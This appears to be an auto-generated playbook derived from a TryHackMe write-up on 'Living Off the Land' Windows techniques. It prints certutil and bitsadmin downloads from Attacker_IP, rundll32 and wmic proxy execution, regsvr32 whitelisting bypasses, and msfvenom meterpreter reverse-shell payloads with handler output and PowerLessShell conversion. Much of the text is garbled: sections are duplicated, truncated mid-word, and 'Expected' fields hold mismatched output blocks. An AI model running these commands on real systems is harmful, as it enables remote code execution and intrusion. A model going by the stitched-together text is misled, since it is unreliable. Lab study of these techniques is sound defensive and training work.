# Living Off the Land

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4B1BBF3F82EB01CC`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Living Off the Land.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Living%20Off%20the%20Land.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

What is "Living Off the Land"? Living Off the Land is a trending term in the red team community. The name is taken from real-life, living by eating the available food on the land. Similarly, adversaries and malware creators take advantage of a target computer's built-in tools and utilities. The term Living Off the Land was introduced at DerbyCon3 in 2013 and has gained more traction in the red team community ever since, becoming an often used and popular technique. These built-in tools perform various regular activities within the target system or network capabilities; however, they are increasingly used and abused, for example, using the CertUtil tool to download malicious files into the ta

## Concept

What is "Living Off the Land"? Living Off the Land is a trending term in the red team community. The name is taken from real-life, living by eating the available food on the land. Similarly, adversaries and malware creators take advantage of a target computer's built-in tools and utilities. The term Living Off the Land was introduced at DerbyCon3 in 2013 and has gained more traction in the red team community ever since, becoming an often used and popular technique. These built-in tools perform various regular activities within the target system or network capabilities; however, they are increasingly used and abused, for example, using the CertUtil tool to download malicious files into the ta

## Objective

Reproduce the documented solution for Living Off the Land and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- This section highlights a couple of interesting techniques used, whether for initial access or persistence. The following techniques belong to the Living Off the Land umbrella sinc
- Shortcuts
- Shortcuts or symbolic links are a technique used for referring to other files or applications within the operating system. Once a user clicks on the shortcut file, the reference fi
- To use the shortcut modification technique, we can set the target section to execute files using:
- Rundll32
- Powershell
- Regsvr32
- Executable on disk

## Tools

python, file, git, whois

## Phases

### analysis: Windows Sysinternals

What is Windows Sysinternals? Windows Sysinternals is a set of tools and advanced system utilities developed to help IT professionals manage, troubleshoot, and diagnose the Windows operating system in various advanced topics. Sysinternals Suite is divided into various categories, including: Disk management Process management Networking tools System information Security tools In order to use the Windows Sysinternals tools, we need to accept the Microsoft license agreement of these tools. We can d

Documented artifact:
Command Prompt

           
			
C:\Users\thm> C:\Tools\SysinternalsSuite\PsExec64.exe

### analysis: File Operations

This task shows commonly used tools based on functionalities and malware activities seen in the real world as well as in the red team engagements. This task will highlight some interesting "Living Off the Land" techniques that aim to be used in a file operation, including download, upload, and encoding. Certutil Certutil is a Windows built-in utility for handling certification services. It is used to dump and display Certification Authority (CA) configuration information and other CA components.

Documented artifact:
Command Prompt

           
			
certutil -URLcache -split -f http://Attacker_IP/payload.exe C:\Windows\Temp\payload.exe

**Expected:** shows commonly used tools based on functionalities and malware activities seen in the real world as well as in the red team engagements.

### analysis: File Operations (command 2)

This task shows commonly used tools based on functionalities and malware activities seen in the real world as well as in the red team engagements. This task will highlight some interesting "Living Off the Land" techniques that aim to be used in a file operation, including download, upload, and encoding. Certutil Certutil is a Windows built-in utility for handling certification services. It is used to dump and display Certification Authority (CA) configuration information and other CA components.

Documented artifact:
Command Prompt

           
			
C:\Users\thm> certutil -encode payload.exe Encoded-payload.txt

**Expected:** shows commonly used tools based on functionalities and malware activities seen in the real world as well as in the red team engagements.

### analysis: File Operations (command 3)

This task shows commonly used tools based on functionalities and malware activities seen in the real world as well as in the red team engagements. This task will highlight some interesting "Living Off the Land" techniques that aim to be used in a file operation, including download, upload, and encoding. Certutil Certutil is a Windows built-in utility for handling certification services. It is used to dump and display Certification Authority (CA) configuration information and other CA components.

Documented artifact:
Command Prompt

           
			
C:\Users\thm>bitsadmin.exe /transfer /Download /priority Foreground http://Attacker_IP/payload.exe c:\Users\thm\Desktop\payload.exe

**Expected:** shows commonly used tools based on functionalities and malware activities seen in the real world as well as in the red team engagements.

### analysis: File Execution

This task shows various ways of executing a binary within the operating system. The typical case of executing a binary involves various known methods such as using the command line cmd.exe or from the desktop. However, other ways exist to achieve payload execution by abusing other system binaries, of which one of the reasons is to hide or harden the payload's process. Based on the MITRE ATT&CK framework, this technique is called Signed Binary Proxy Execution or Indirect Command Execution, where

Documented artifact:
Command Prompt

           
			
C:\Users\thm> explorer.exe /root,"C:\Windows\System32\calc.exe"

**Expected:** shows various ways of executing a binary within the operating system.

### analysis: File Execution (command 2)

This task shows various ways of executing a binary within the operating system. The typical case of executing a binary involves various known methods such as using the command line cmd.exe or from the desktop. However, other ways exist to achieve payload execution by abusing other system binaries, of which one of the reasons is to hide or harden the payload's process. Based on the MITRE ATT&CK framework, this technique is called Signed Binary Proxy Execution or Indirect Command Execution, where

Documented artifact:
Command Prompt

           
			
C:\Users\thm>wmic.exe process call create calc
Executing (Win32_Process)->Create()
Method execution successful.
Out Parameters:
instance of __PARAMETERS
{
        ProcessId = 1740;
        ReturnValue = 0;
};

C:\Users\thm>

**Expected:** shows various ways of executing a binary within the operating system.

### analysis: File Execution (command 3)

This task shows various ways of executing a binary within the operating system. The typical case of executing a binary involves various known methods such as using the command line cmd.exe or from the desktop. However, other ways exist to achieve payload execution by abusing other system binaries, of which one of the reasons is to hide or harden the payload's process. Based on the MITRE ATT&CK framework, this technique is called Signed Binary Proxy Execution or Indirect Command Execution, where

Documented artifact:
Command Prompt

           
			
C:\Users\thm> rundll32.exe javascript:"\..\mshtml.dll,RunHTMLApplication ";eval("w=new ActiveXObject(\"WScript.Shell\");w.run(\"calc\");window.close()");

**Expected:** shows various ways of executing a binary within the operating system.

### exploitation: Application Whitelisting Bypasses

Bypassing Application Whitelisting Application Whitelisting is a Microsoft endpoint security feature that prevents malicious and unauthorized programs from executing in real-time. Application whitelisting is rule-based, where it specifies a list of approved applications or executable files that are allowed to be present and executed on an operating system. This task focuses on LOLBAS examples that are used to bypass the Windows application whitelisting. Regsvr32 Regsvr32 is a Microsoft command-l

Documented artifact:
Terminal

           
			
user@machine$ python3 -m http.server 1337

**Expected:** Terminal

           
			
user@machine$ msfvenom -p windows/meterpreter/reverse_tcp LHOST=tun0 LPORT=443 -f dll -a x86 > live0fftheland.dll 
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload 
No encoder specified, outputting raw payload 
Payload size: 375 bytes 
Final size of dll file: 8704 bytes 

user@machine$ user@machine$ msfconsole -q 
msf6 > use exploit/multi/handler 
[*] Using configured payload generic/shell_reverse_tcp 
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp 
payload => windows/meterpreter/reverse_tcp 
msf6 exploit(multi/handler) > set LHOST ATTACKBOX_IP
LHOST => ATTACKBOX_IP
msf6 exploit(multi/handler) > set LPORT 443 
LPORT => 443 
msf6 exploit(multi/handler) > exploit 

[*] Started reverse TCP handler on ATTACKBOX_IP:443
...
Terminal

           
			
msf6 > exploit(multi/handler) > exploit 

[*] Started reverse TCP handler on ATTACKBOX_IP:443 
[*] Sending stage (175174 bytes) to {target_ip} 
[*] Meterpreter session 1 opened (ATTACKBOX_IP:443 -> {target_ip}:52845 ) at 2022-01-20 05:51:31 -0600
...
download 
PS C:\Users\thm> c:\Windows\System32\regsvr32.exe /s /n /u /i:http://example.com/file.sct

### exploitation: Application Whitelisting Bypasses (command 2)

Bypassing Application Whitelisting Application Whitelisting is a Microsoft endpoint security feature that prevents malicious and unauthorized programs from executing in real-time. Application whitelisting is rule-based, where it specifies a list of approved applications or executable files that are allowed to be present and executed on an operating system. This task focuses on LOLBAS examples that are used to bypass the Windows application whitelisting. Regsvr32 Regsvr32 is a Microsoft command-l

Documented artifact:
Command Prompt

           
			
C:\Users\thm> c:\Windows\System32\regsvr32.exe c:\Users\thm\Downloads\live0fftheland.dll
or
C:\Users\thm> c:\Windows\System32\regsvr32.exe /s /n /u /i:http://example.com/file.sct Downloads\live0fftheland.dll

**Expected:** Terminal

           
			
user@machine$ msfvenom -p windows/meterpreter/reverse_tcp LHOST=tun0 LPORT=443 -f dll -a x86 > live0fftheland.dll 
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload 
No encoder specified, outputting raw payload 
Payload size: 375 bytes 
Final size of dll file: 8704 bytes 

user@machine$ user@machine$ msfconsole -q 
msf6 > use exploit/multi/handler 
[*] Using configured payload generic/shell_reverse_tcp 
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp 
payload => windows/meterpreter/reverse_tcp 
msf6 exploit(multi/handler) > set LHOST ATTACKBOX_IP
LHOST => ATTACKBOX_IP
msf6 exploit(multi/handler) > set LPORT 443 
LPORT => 443 
msf6 exploit(multi/handler) > exploit 

[*] Started reverse TCP handler on ATTACKBOX_IP:443
...
Terminal

           
			
msf6 > exploit(multi/handler) > exploit 

[*] Started reverse TCP handler on ATTACKBOX_IP:443 
[*] Sending stage (175174 bytes) to {target_ip} 
[*] Meterpreter session 1 opened (ATTACKBOX_IP:443 -> {target_ip}:52845 ) at 2022-01-20 05:51:31 -0600
...
download 
PS C:\Users\thm> c:\Windows\System32\regsvr32.exe /s /n /u /i:http://example.com/file.sct

### analysis: Other Techniques

This section highlights a couple of interesting techniques used, whether for initial access or persistence. The following techniques belong to the Living Off the Land umbrella since they can be used as part of the Windows environment utilities. Shortcuts Shortcuts or symbolic links are a technique used for referring to other files or applications within the operating system. Once a user clicks on the shortcut file, the reference file or application is executed. Often, the Red team leverages this

Documented artifact:
Terminal

           
			
user@machine$ git clone https://github.com/Mr-Un1k0d3r/PowerLessShell.git

**Expected:** Terminal

           
			
user@machine$ msfconsole -q -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_winhttps; set lhost AttackBox_IP;set lport 4443;exploit"
[*] Using configured payload generic/shell_reverse_tcp
payload => windows/meterpreter/reverse_winhttps
lhost => AttackBox_IP lport => 4443
[*] Started HTTPS reverse handler on https://AttackBox_IP:4443
...
──(kali㉿kali)-[~]
└─$ git clone https://github.com/Mr-Un1k0d3r/PowerLessShell.git
Cloning into 'PowerLessShell'...
remote: Enumerating objects: 368, done.
remote: Counting objects: 100% (45/45), done.
remote: Compressing objects: 100% (42/42), done.
remote: Total 368 (delta 25), reused 5 (delta 2), pack-reused 323
Receiving objects: 100% (368/368), 111.97 KiB | 301.00 KiB/s, done.
Resolving deltas: 100% (207/207), done.
                                                                                   
┌──(kali㉿kali)-[~]
└─$ ls
armitage-tmp  dict.lst      live0fftheland.dll  PowerLessShell  thm.hta
book.txt      Documents     multi_launcher      Public          usernames-list.txt
clinic.lst    Downloads     Music               snmpcheck       Videos
crunch.txt    ftp_flag.txt  payload.hta         stag

### analysis: Other Techniques (command 2)

This section highlights a couple of interesting techniques used, whether for initial access or persistence. The following techniques belong to the Living Off the Land umbrella since they can be used as part of the Windows environment utilities. Shortcuts Shortcuts or symbolic links are a technique used for referring to other files or applications within the operating system. Once a user clicks on the shortcut file, the reference file or application is executed. Often, the Red team leverages this

Documented artifact:
Terminal

           
			
user@machine$ msfvenom -p windows/meterpreter/reverse_winhttps LHOST=AttackBox_IP LPORT=4443 -f psh-reflection > liv0ff.ps1

**Expected:** Terminal

           
			
user@machine$ msfconsole -q -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_winhttps; set lhost AttackBox_IP;set lport 4443;exploit"
[*] Using configured payload generic/shell_reverse_tcp
payload => windows/meterpreter/reverse_winhttps
lhost => AttackBox_IP lport => 4443
[*] Started HTTPS reverse handler on https://AttackBox_IP:4443
...
──(kali㉿kali)-[~]
└─$ git clone https://github.com/Mr-Un1k0d3r/PowerLessShell.git
Cloning into 'PowerLessShell'...
remote: Enumerating objects: 368, done.
remote: Counting objects: 100% (45/45), done.
remote: Compressing objects: 100% (42/42), done.
remote: Total 368 (delta 25), reused 5 (delta 2), pack-reused 323
Receiving objects: 100% (368/368), 111.97 KiB | 301.00 KiB/s, done.
Resolving deltas: 100% (207/207), done.
                                                                                   
┌──(kali㉿kali)-[~]
└─$ ls
armitage-tmp  dict.lst      live0fftheland.dll  PowerLessShell  thm.hta
book.txt      Documents     multi_launcher      Public          usernames-list.txt
clinic.lst    Downloads     Music               snmpcheck       Videos
crunch.txt    ftp_flag.txt  payload.hta         stag

### analysis: Other Techniques (command 3)

This section highlights a couple of interesting techniques used, whether for initial access or persistence. The following techniques belong to the Living Off the Land umbrella since they can be used as part of the Windows environment utilities. Shortcuts Shortcuts or symbolic links are a technique used for referring to other files or applications within the operating system. Once a user clicks on the shortcut file, the reference file or application is executed. Often, the Red team leverages this

Documented artifact:
Terminal

           
			
user@machine$ python2 PowerLessShell.py -type powershell -source /tmp/liv0ff.ps1 -output liv0ff.csproj

**Expected:** Terminal

           
			
user@machine$ msfconsole -q -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_winhttps; set lhost AttackBox_IP;set lport 4443;exploit"
[*] Using configured payload generic/shell_reverse_tcp
payload => windows/meterpreter/reverse_winhttps
lhost => AttackBox_IP lport => 4443
[*] Started HTTPS reverse handler on https://AttackBox_IP:4443
...
──(kali㉿kali)-[~]
└─$ git clone https://github.com/Mr-Un1k0d3r/PowerLessShell.git
Cloning into 'PowerLessShell'...
remote: Enumerating objects: 368, done.
remote: Counting objects: 100% (45/45), done.
remote: Compressing objects: 100% (42/42), done.
remote: Total 368 (delta 25), reused 5 (delta 2), pack-reused 323
Receiving objects: 100% (368/368), 111.97 KiB | 301.00 KiB/s, done.
Resolving deltas: 100% (207/207), done.
                                                                                   
┌──(kali㉿kali)-[~]
└─$ ls
armitage-tmp  dict.lst      live0fftheland.dll  PowerLessShell  thm.hta
book.txt      Documents     multi_launcher      Public          usernames-list.txt
clinic.lst    Downloads     Music               snmpcheck       Videos
crunch.txt    ftp_flag.txt  payload.hta         stag

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Living Off the Land.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Living%20Off%20the%20Land.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
